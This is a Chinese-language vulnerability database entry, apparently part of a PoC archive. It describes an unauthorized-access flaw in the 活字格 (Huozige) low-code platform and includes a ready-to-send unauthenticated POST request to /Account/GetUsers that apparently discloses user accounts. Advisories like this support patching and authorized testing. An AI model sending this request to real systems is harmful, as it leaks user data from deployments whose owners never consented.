---
title: 活字格低代码开发平台 /Account/GetUsers 未授权访问漏洞
cve: ''
severity: 高危
type: 未授权访问
vendor: ''
product: 活字格
published: '2024-12-09'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/b887e0cb-da5c-4132-9cfb-8556c7af43a0
biupoc_url: https://poc.biu.life/ti/qvpRLeHuztIPypD3wwp__o7NWb9CrerdplO3T5BedLr2RkkTijtvmoxTHmYcNAnv3ATk0aFw0s2rkLWEK0zke5AXGMLX2uoGXVhpp7Ky2yzx0pxdSba4Ps4xo9zUmwETVw
references:
- https://www.secevery.com/toBugInfo?id=1866043831118249986
---

# 活字格低代码开发平台 /Account/GetUsers 未授权访问漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/qvpRLeHuztIPypD3wwp__o7NWb9CrerdplO3T5BedLr2RkkTijtvmoxTHmYcNAnv3ATk0aFw0s2rkLWEK0zke5AXGMLX2uoGXVhpp7Ky2yzx0pxdSba4Ps4xo9zUmwETVw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：未授权访问
- **影响产品**：活字格
- **收录日期**：2024-12-09
- **PoC 状态**：Public

## 描述

未授权访问漏洞是指攻击者未经过身份验证或绕过身份验证机制，就能够访问系统资源或执行敏感操作的安全漏洞。这种漏洞可能导致敏感信息泄露、数据篡改、服务中断等严重后果，给系统安全性带来极大威胁。

## PoC

```http
POST /Account/GetUsers HTTP/1.1
Content-Type: application/json

{}
```

独立文件：[`pocs/2024/2024_活字格低代码开发平台-account-getusers-未授权访问漏洞.http`](../../pocs/2024/2024_活字格低代码开发平台-account-getusers-未授权访问漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/b887e0cb-da5c-4132-9cfb-8556c7af43a0
- https://www.secevery.com/toBugInfo?id=1866043831118249986
